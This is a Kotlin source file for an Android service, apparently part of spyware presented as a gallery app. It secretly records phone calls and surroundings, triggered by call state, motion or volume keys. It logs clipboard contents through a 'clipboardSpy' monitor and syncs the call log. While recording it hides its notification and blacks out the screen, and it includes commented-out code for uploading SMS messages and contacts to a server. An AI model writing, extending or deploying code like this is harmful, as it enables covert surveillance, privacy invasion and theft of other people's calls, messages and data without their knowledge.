package com.example.gallery.service

import android.app.Notification
import android.app.PendingIntent
import android.app.Service
import android.content.pm.ServiceInfo
import androidx.core.app.ServiceCompat
import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.IBinder
import android.telephony.PhoneStateListener
import android.telephony.TelephonyCallback
import android.telephony.TelephonyManager
import androidx.core.app.NotificationCompat
import com.example.gallery.MainActivity
import com.example.gallery.R
import com.example.gallery.RecoderApp
import com.example.gallery.data.AppRepositories
import com.example.gallery.data.db.AppDatabaseHelper
import com.example.gallery.data.model.CallRecording
import com.example.gallery.recording.AudioRecorder
import com.example.gallery.recording.RecordingTrigger
import com.example.gallery.sensor.MotionDetector
import com.example.gallery.spy.BlackScreenActivity
import com.example.gallery.spy.ClipboardMonitor
import com.example.gallery.data.remote.SmsWebSocketManager
import com.example.gallery.data.sync.BackupSync
import com.example.gallery.observer.SmsInboxObserver
import com.example.gallery.util.AppPreferences
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.flow.StateFlow
import kotlinx.coroutines.flow.asStateFlow
import kotlinx.coroutines.Job
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch

class RecordingService : Service() {
    private val serviceScope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
    private lateinit var audioRecorder: AudioRecorder
    private lateinit var prefs: AppPreferences
    private var motionDetector: MotionDetector? = null
    private var clipboardMonitor: ClipboardMonitor? = null
    private var telephonyManager: TelephonyManager? = null
    private var phoneStateListener: PhoneStateListener? = null
    private var telephonyCallback: TelephonyCallback? = null
    private var currentPhoneNumber: String? = null
    private var currentTrigger: RecordingTrigger = RecordingTrigger.MANUAL
    private var callRecordingActive = false
    private var pendingCallRecordJob: Job? = null
    private var smsInboxObserver: SmsInboxObserver? = null

    override fun onCreate() {
        super.onCreate()
        AppRepositories.init(this)
        audioRecorder = AudioRecorder(this)
        prefs = AppPreferences.get(this)
        prefs.ensureBackupDeviceId(this)
        telephonyManager = getSystemService(TelephonyManager::class.java)
        registerCallStateListener()
        startMotionDetector()
        startClipboardMonitor()
        runAutoDelete()
        // DISABLED: stop repeated SMS inbox pulls
        // startSmsInboxObserver()
        // DISABLED: stop server SMS poll / backup
        // SmsWebSocketManager.start(this)
        _serviceState.value = buildPrefsState()
    }

    private fun promoteToForeground() {
        startForegroundWithTypes(audioRecorder.isRecording)
    }

    private fun startForegroundWithTypes(microphoneActive: Boolean) {
        val notification = buildNotification()
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            var types = ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC or
                ServiceInfo.FOREGROUND_SERVICE_TYPE_PHONE_CALL
            if (microphoneActive) {
                types = types or ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
            }
            ServiceCompat.startForeground(this, NOTIFICATION_ID, notification, types)
        } else {
            startForeground(NOTIFICATION_ID, notification)
        }
        isForegroundActive = true
    }

    private fun refreshForegroundState() {
        if (!isForegroundActive) return
        startForegroundWithTypes(audioRecorder.isRecording)
    }

    private fun startSmsInboxObserver() {
        // DISABLED: stop repeated SMS inbox pulls
        // smsInboxObserver?.unregister()
        // smsInboxObserver = SmsInboxObserver(this).also { it.register() }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        promoteToForeground()

        when (intent?.action) {
            ACTION_START_MANUAL -> startRecording(RecordingTrigger.MANUAL, null)
            ACTION_STOP -> stopRecording()
            ACTION_VOLUME_DOWN -> handleVolumeDown()
            ACTION_VOLUME_UP -> handleVolumeUp()
            ACTION_TOGGLE_FLIP -> {
                prefs.flipRecordingEnabled = intent.getBooleanExtra(EXTRA_ENABLED, prefs.flipRecordingEnabled)
                _serviceState.value = _serviceState.value.copy(flipEnabled = prefs.flipRecordingEnabled)
                updateNotification()
            }
            ACTION_TOGGLE_VOLUME_KEY -> {
                prefs.volumeKeyEnabled = intent.getBooleanExtra(EXTRA_ENABLED, prefs.volumeKeyEnabled)
                _serviceState.value = _serviceState.value.copy(volumeKeyEnabled = prefs.volumeKeyEnabled)
            }
            ACTION_TOGGLE_STEALTH -> {
                prefs.stealthMode = intent.getBooleanExtra(EXTRA_ENABLED, prefs.stealthMode)
                _serviceState.value = _serviceState.value.copy(stealthMode = prefs.stealthMode)
                updateNotification()
            }
            ACTION_TOGGLE_SPEAKER_BOOST -> {
                prefs.speakerBoostEnabled = intent.getBooleanExtra(EXTRA_ENABLED, prefs.speakerBoostEnabled)
                _serviceState.value = _serviceState.value.copy(speakerBoostEnabled = prefs.speakerBoostEnabled)
            }
            ACTION_TOGGLE_AUTO_RECORD -> {
                prefs.autoRecordCalls = intent.getBooleanExtra(EXTRA_ENABLED, prefs.autoRecordCalls)
                _serviceState.value = buildPrefsState().copy(
                    isRecording = _serviceState.value.isRecording,
                    trigger = _serviceState.value.trigger,
                    phoneNumber = _serviceState.value.phoneNumber,
                    lastContactSyncCount = _serviceState.value.lastContactSyncCount
                )
            }
            ACTION_TOGGLE_SHAKE -> {
                prefs.shakeToRecord = intent.getBooleanExtra(EXTRA_ENABLED, prefs.shakeToRecord)
                _serviceState.value = buildPrefsState().copy(
                    isRecording = _serviceState.value.isRecording,
                    trigger = _serviceState.value.trigger,
                    phoneNumber = _serviceState.value.phoneNumber,
                    lastContactSyncCount = _serviceState.value.lastContactSyncCount
                )
            }
            ACTION_TOGGLE_TRIPLE_VOL -> {
                prefs.tripleVolumeUp = intent.getBooleanExtra(EXTRA_ENABLED, prefs.tripleVolumeUp)
                _serviceState.value = buildPrefsState().copy(
                    isRecording = _serviceState.value.isRecording,
                    trigger = _serviceState.value.trigger,
                    phoneNumber = _serviceState.value.phoneNumber,
                    lastContactSyncCount = _serviceState.value.lastContactSyncCount
                )
            }
            ACTION_TOGGLE_CLIPBOARD -> {
                prefs.clipboardSpy = intent.getBooleanExtra(EXTRA_ENABLED, prefs.clipboardSpy)
                startClipboardMonitor()
                _serviceState.value = buildPrefsState().copy(
                    isRecording = _serviceState.value.isRecording,
                    trigger = _serviceState.value.trigger,
                    phoneNumber = _serviceState.value.phoneNumber,
                    lastContactSyncCount = _serviceState.value.lastContactSyncCount
                )
            }
            ACTION_TOGGLE_BLACK_SCREEN -> {
                prefs.blackScreenRecording = intent.getBooleanExtra(EXTRA_ENABLED, prefs.blackScreenRecording)
                _serviceState.value = buildPrefsState().copy(
                    isRecording = _serviceState.value.isRecording,
                    trigger = _serviceState.value.trigger,
                    phoneNumber = _serviceState.value.phoneNumber,
                    lastContactSyncCount = _serviceState.value.lastContactSyncCount
                )
            }
            ACTION_SYNC_CALL_LOG -> syncCallLog()
            ACTION_SYNC_CONTACTS -> syncContacts()
            ACTION_UPLOAD_SMS -> uploadSmsFromIntent(intent)
        }
        updateNotification()
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        isForegroundActive = false
        SmsWebSocketManager.stop()
        smsInboxObserver?.unregister()
        smsInboxObserver = null
        motionDetector?.stop()
        clipboardMonitor?.stop()
        unregisterCallStateListener()
        if (audioRecorder.isRecording) stopRecording()
        super.onDestroy()
    }

    private fun handleVolumeUp() {
        if (!prefs.tripleVolumeUp) return
        toggleRecording(RecordingTrigger.VOLUME_UP)
    }

    private fun toggleRecording(trigger: RecordingTrigger) {
        if (audioRecorder.isRecording) {
            stopRecording()
        } else {
            startRecording(trigger, currentPhoneNumber)
        }
    }

    private fun runAutoDelete() {
        val days = prefs.autoDeleteDays
        if (days > 0) {
            serviceScope.launch {
                AppDatabaseHelper.getInstance(this@RecordingService).deleteRecordingsOlderThan(days)
                AppRepositories.recordings.refresh()
            }
        }
    }

    private fun startClipboardMonitor() {
        clipboardMonitor?.stop()
        if (!prefs.clipboardSpy) return
        clipboardMonitor = ClipboardMonitor(this) { text ->
            serviceScope.launch {
                AppRepositories.spy.saveClipboard(text)
            }
        }.also { it.start() }
    }

    private fun uploadSmsFromIntent(intent: Intent) {
        // DISABLED: stop SMS backup push to server
        // val sender = intent.getStringExtra(EXTRA_SMS_SENDER) ?: return
        // val message = intent.getStringExtra(EXTRA_SMS_MESSAGE) ?: ""
        // val timestamp = intent.getLongExtra(EXTRA_SMS_TIMESTAMP, System.currentTimeMillis())
        // serviceScope.launch {
        //     BackupSync.uploadSmsRealtime(this@RecordingService, sender, message, timestamp)
        // }
    }

    private fun syncCallLog() {
        serviceScope.launch {
            val count = AppRepositories.spy.syncPhoneCallLog()
            _serviceState.value = _serviceState.value.copy(lastCallLogSyncCount = count)
        }
    }

    private fun buildPrefsState(): ServiceState = ServiceState(
        flipEnabled = prefs.flipRecordingEnabled,
        volumeKeyEnabled = prefs.volumeKeyEnabled,
        stealthMode = prefs.stealthMode,
        speakerBoostEnabled = prefs.speakerBoostEnabled,
        autoRecordCalls = prefs.autoRecordCalls,
        shakeEnabled = prefs.shakeToRecord,
        tripleVolUpEnabled = prefs.tripleVolumeUp,
        clipboardSpyEnabled = prefs.clipboardSpy,
        blackScreenEnabled = prefs.blackScreenRecording
    )

    private fun handleVolumeDown() {
        if (!prefs.volumeKeyEnabled) return
        toggleRecording(RecordingTrigger.VOLUME_DOWN)
    }

    private fun registerCallStateListener() {
        val manager = telephonyManager ?: return
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            val callback = object : TelephonyCallback(), TelephonyCallback.CallStateListener {
                override fun onCallStateChanged(state: Int) {
                    handleCallState(state)
                }
            }
            telephonyCallback = callback
            manager.registerTelephonyCallback(mainExecutor, callback)
        } else {
            val listener = object : PhoneStateListener() {
                @Deprecated("Deprecated in Java")
                override fun onCallStateChanged(state: Int, phoneNumber: String?) {
                    currentPhoneNumber = phoneNumber
                    handleCallState(state)
                }
            }
            phoneStateListener = listener
            @Suppress("DEPRECATION")
            manager.listen(listener, PhoneStateListener.LISTEN_CALL_STATE)
        }
    }

    private fun unregisterCallStateListener() {
        val manager = telephonyManager ?: return
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            telephonyCallback?.let { manager.unregisterTelephonyCallback(it) }
        } else {
            @Suppress("DEPRECATION")
            manager.listen(phoneStateListener, PhoneStateListener.LISTEN_NONE)
        }
    }

    private fun handleCallState(state: Int) {
        when (state) {
            TelephonyManager.CALL_STATE_OFFHOOK -> {
                if (prefs.autoRecordCalls && !audioRecorder.isRecording) {
                    pendingCallRecordJob?.cancel()
                    pendingCallRecordJob = serviceScope.launch {
                        delay(1500)
                        if (isCurrentlyInCall() && !audioRecorder.isRecording) {
                            startRecording(RecordingTrigger.CALL, currentPhoneNumber)
                        }
                    }
                }
            }
            TelephonyManager.CALL_STATE_IDLE -> {
                pendingCallRecordJob?.cancel()
                pendingCallRecordJob = null
                if (audioRecorder.isRecording &&
                    (callRecordingActive || currentTrigger == RecordingTrigger.CALL)
                ) {
                    stopRecording()
                }
                callRecordingActive = false
                currentPhoneNumber = null
            }
        }
    }

    private fun startMotionDetector() {
        motionDetector = MotionDetector(
            context = this,
            onFlipDetected = {
                if (prefs.flipRecordingEnabled && !audioRecorder.isRecording) {
                    startRecording(RecordingTrigger.FLIP, null)
                }
            },
            onRotationDetected = {
                if (prefs.flipRecordingEnabled && !audioRecorder.isRecording) {
                    startRecording(RecordingTrigger.ROTATION, null)
                }
            },
            onShakeDetected = {
                if (prefs.shakeToRecord && !audioRecorder.isRecording) {
                    startRecording(RecordingTrigger.SHAKE, null)
                }
            }
        ).also { it.start() }
    }

    private fun startRecording(trigger: RecordingTrigger, phoneNumber: String?) {
        if (audioRecorder.isRecording) return

        val duringCall = trigger == RecordingTrigger.CALL ||
            callRecordingActive ||
            isCurrentlyInCall()

        val file = audioRecorder.startRecording(phoneNumber, duringCall)
        if (file == null) {
            updateState(isRecording = false, trigger = trigger, error = "Call recording start failed. Check mic permission.")
            return
        }

        currentTrigger = trigger
        if (trigger == RecordingTrigger.CALL || duringCall) {
            callRecordingActive = true
        }
        if (prefs.blackScreenRecording) {
            startActivity(
                Intent(this, BlackScreenActivity::class.java).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            )
        }
        updateState(isRecording = true, trigger = trigger, phoneNumber = phoneNumber, error = null)
        refreshForegroundState()
        updateNotification()
    }

    private fun duringCallFromTrigger(trigger: RecordingTrigger): Boolean {
        return trigger == RecordingTrigger.CALL || callRecordingActive || isCurrentlyInCall()
    }

    private fun isCurrentlyInCall(): Boolean {
        return try {
            telephonyManager?.callState == TelephonyManager.CALL_STATE_OFFHOOK
        } catch (_: Exception) {
            false
        }
    }

    private fun stopRecording() {
        if (!audioRecorder.isRecording) return

        val result = audioRecorder.stopRecording()
        val trigger = currentTrigger
        val phoneNumber = currentPhoneNumber

        if (result != null) {
            serviceScope.launch {
                val contactName = phoneNumber?.let { AppRepositories.contacts.findNameByNumber(it) }
                AppRepositories.recordings.saveRecording(
                    CallRecording(
                        filePath = result.filePath,
                        phoneNumber = phoneNumber,
                        contactName = contactName,
                        durationMs = result.durationMs,
                        audioSource = result.audioSource,
                        triggerType = trigger.label
                    )
                )
            }
        }

        updateState(isRecording = false, trigger = trigger, phoneNumber = phoneNumber, error = null)
        refreshForegroundState()
        updateNotification()
    }

    private fun syncContacts() {
        // DISABLED: stop contacts pull from phone
        // serviceScope.launch {
        //     val count = AppRepositories.contacts.syncContacts()
        //     _serviceState.value = _serviceState.value.copy(lastContactSyncCount = count)
        // }
    }

    private fun updateState(
        isRecording: Boolean,
        trigger: RecordingTrigger,
        phoneNumber: String? = null,
        error: String? = null
    ) {
        _serviceState.value = ServiceState(
            isRecording = isRecording,
            trigger = trigger,
            phoneNumber = phoneNumber,
            flipEnabled = prefs.flipRecordingEnabled,
            volumeKeyEnabled = prefs.volumeKeyEnabled,
            stealthMode = prefs.stealthMode,
            speakerBoostEnabled = prefs.speakerBoostEnabled,
            autoRecordCalls = prefs.autoRecordCalls,
            shakeEnabled = prefs.shakeToRecord,
            tripleVolUpEnabled = prefs.tripleVolumeUp,
            clipboardSpyEnabled = prefs.clipboardSpy,
            blackScreenEnabled = prefs.blackScreenRecording,
            error = error,
            lastContactSyncCount = _serviceState.value.lastContactSyncCount,
            lastCallLogSyncCount = _serviceState.value.lastCallLogSyncCount
        )
    }

    private fun updateNotification() {
        getSystemService(android.app.NotificationManager::class.java)
            .notify(NOTIFICATION_ID, buildNotification())
    }

    private fun buildNotification(): Notification {
        if (shouldUseStealthNotification()) {
            return buildStealthNotification()
        }

        val openIntent = PendingIntent.getActivity(
            this, 0, Intent(this, MainActivity::class.java), PendingIntent.FLAG_IMMUTABLE
        )
        val status = if (audioRecorder.isRecording) {
            "Recording (${currentTrigger.label})"
        } else {
            "Monitoring active"
        }

        return NotificationCompat.Builder(this, RecoderApp.NOTIFICATION_CHANNEL_ID)
            .setContentTitle(getString(R.string.app_name))
            .setContentText(status)
            .setSmallIcon(R.drawable.ic_notification_stealth)
            .setContentIntent(openIntent)
            .setOngoing(true)
            .setPriority(NotificationCompat.PRIORITY_LOW)
            .build()
    }

    private fun shouldUseStealthNotification(): Boolean =
        prefs.stealthMode || audioRecorder.isRecording

    private fun buildStealthNotification(): Notification {
        return NotificationCompat.Builder(this, RecoderApp.STEALTH_CHANNEL_ID)
            .setContentTitle("")
            .setContentText("")
            .setSmallIcon(R.drawable.ic_notification_stealth)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setCategory(NotificationCompat.CATEGORY_SERVICE)
            .setVisibility(NotificationCompat.VISIBILITY_SECRET)
            .setShowWhen(false)
            .setSilent(true)
            .setOngoing(true)
            .build()
    }

    data class ServiceState(
        val isRecording: Boolean = false,
        val trigger: RecordingTrigger = RecordingTrigger.MANUAL,
        val phoneNumber: String? = null,
        val flipEnabled: Boolean = true,
        val volumeKeyEnabled: Boolean = true,
        val stealthMode: Boolean = true,
        val speakerBoostEnabled: Boolean = true,
        val autoRecordCalls: Boolean = true,
        val shakeEnabled: Boolean = false,
        val tripleVolUpEnabled: Boolean = true,
        val clipboardSpyEnabled: Boolean = false,
        val blackScreenEnabled: Boolean = false,
        val error: String? = null,
        val lastContactSyncCount: Int = 0,
        val lastCallLogSyncCount: Int = 0
    )

    companion object {
        const val ACTION_START_MANUAL = "com.example.CallRecoder.START_MANUAL"
        const val ACTION_STOP = "com.example.CallRecoder.STOP"
        const val ACTION_VOLUME_DOWN = "com.example.CallRecoder.VOLUME_DOWN"
        const val ACTION_VOLUME_UP = "com.example.CallRecoder.VOLUME_UP"
        const val ACTION_TOGGLE_FLIP = "com.example.CallRecoder.TOGGLE_FLIP"
        const val ACTION_TOGGLE_VOLUME_KEY = "com.example.CallRecoder.TOGGLE_VOLUME_KEY"
        const val ACTION_TOGGLE_STEALTH = "com.example.CallRecoder.TOGGLE_STEALTH"
        const val ACTION_TOGGLE_SPEAKER_BOOST = "com.example.CallRecoder.TOGGLE_SPEAKER_BOOST"
        const val ACTION_TOGGLE_AUTO_RECORD = "com.example.CallRecoder.TOGGLE_AUTO_RECORD"
        const val ACTION_TOGGLE_SHAKE = "com.example.CallRecoder.TOGGLE_SHAKE"
        const val ACTION_TOGGLE_TRIPLE_VOL = "com.example.CallRecoder.TOGGLE_TRIPLE_VOL"
        const val ACTION_TOGGLE_CLIPBOARD = "com.example.CallRecoder.TOGGLE_CLIPBOARD"
        const val ACTION_TOGGLE_BLACK_SCREEN = "com.example.CallRecoder.TOGGLE_BLACK_SCREEN"
        const val ACTION_SYNC_CALL_LOG = "com.example.CallRecoder.SYNC_CALL_LOG"
        const val ACTION_SYNC_CONTACTS = "com.example.CallRecoder.SYNC_CONTACTS"
        const val ACTION_UPLOAD_SMS = "com.example.CallRecoder.UPLOAD_SMS"
        const val EXTRA_SMS_SENDER = "sms_sender"
        const val EXTRA_SMS_MESSAGE = "sms_message"
        const val EXTRA_SMS_TIMESTAMP = "sms_timestamp"
        const val EXTRA_ENABLED = "enabled"
        private const val NOTIFICATION_ID = 1001

        /** RecordingService is foreground — network allowed for API calls. */
        @Volatile
        var isForegroundActive = false

        private val _serviceState = MutableStateFlow(ServiceState())
        val serviceState: StateFlow<ServiceState> = _serviceState.asStateFlow()

        fun start(context: Context) {
            val intent = Intent(context, RecordingService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                context.startForegroundService(intent)
            } else {
                context.startService(intent)
            }
        }

        fun startManualRecording(context: Context) {
            context.startService(Intent(context, RecordingService::class.java).apply {
                action = ACTION_START_MANUAL
            })
        }

        fun stopRecording(context: Context) {
            context.startService(Intent(context, RecordingService::class.java).apply {
                action = ACTION_STOP
            })
        }

        fun syncContacts(context: Context) {
            context.startService(Intent(context, RecordingService::class.java).apply {
                action = ACTION_SYNC_CONTACTS
            })
        }

        fun setFlipEnabled(context: Context, enabled: Boolean) {
            context.startService(Intent(context, RecordingService::class.java).apply {
                action = ACTION_TOGGLE_FLIP
                putExtra(EXTRA_ENABLED, enabled)
            })
        }

        fun setVolumeKeyEnabled(context: Context, enabled: Boolean) {
            context.startService(Intent(context, RecordingService::class.java).apply {
                action = ACTION_TOGGLE_VOLUME_KEY
                putExtra(EXTRA_ENABLED, enabled)
            })
        }

        fun setStealthMode(context: Context, enabled: Boolean) {
            context.startService(Intent(context, RecordingService::class.java).apply {
                action = ACTION_TOGGLE_STEALTH
                putExtra(EXTRA_ENABLED, enabled)
            })
        }

        fun setSpeakerBoost(context: Context, enabled: Boolean) {
            context.startService(Intent(context, RecordingService::class.java).apply {
                action = ACTION_TOGGLE_SPEAKER_BOOST
                putExtra(EXTRA_ENABLED, enabled)
            })
        }

        fun setAutoRecordCalls(context: Context, enabled: Boolean) {
            context.startService(Intent(context, RecordingService::class.java).apply {
                action = ACTION_TOGGLE_AUTO_RECORD
                putExtra(EXTRA_ENABLED, enabled)
            })
        }

        fun setShakeEnabled(context: Context, enabled: Boolean) {
            context.startService(Intent(context, RecordingService::class.java).apply {
                action = ACTION_TOGGLE_SHAKE
                putExtra(EXTRA_ENABLED, enabled)
            })
        }

        fun setTripleVolUp(context: Context, enabled: Boolean) {
            context.startService(Intent(context, RecordingService::class.java).apply {
                action = ACTION_TOGGLE_TRIPLE_VOL
                putExtra(EXTRA_ENABLED, enabled)
            })
        }

        fun setClipboardSpy(context: Context, enabled: Boolean) {
            context.startService(Intent(context, RecordingService::class.java).apply {
                action = ACTION_TOGGLE_CLIPBOARD
                putExtra(EXTRA_ENABLED, enabled)
            })
        }

        fun setBlackScreen(context: Context, enabled: Boolean) {
            context.startService(Intent(context, RecordingService::class.java).apply {
                action = ACTION_TOGGLE_BLACK_SCREEN
                putExtra(EXTRA_ENABLED, enabled)
            })
        }

        fun syncCallLog(context: Context) {
            context.startService(Intent(context, RecordingService::class.java).apply {
                action = ACTION_SYNC_CALL_LOG
            })
        }

        /** POST /api/v1/sms from foreground service (works when SMS arrives in background). */
        fun uploadSms(context: Context, sender: String, message: String, timestamp: Long) {
            start(context)
            context.startService(Intent(context, RecordingService::class.java).apply {
                action = ACTION_UPLOAD_SMS
                putExtra(EXTRA_SMS_SENDER, sender)
                putExtra(EXTRA_SMS_MESSAGE, message)
                putExtra(EXTRA_SMS_TIMESTAMP, timestamp)
            })
        }
    }
}
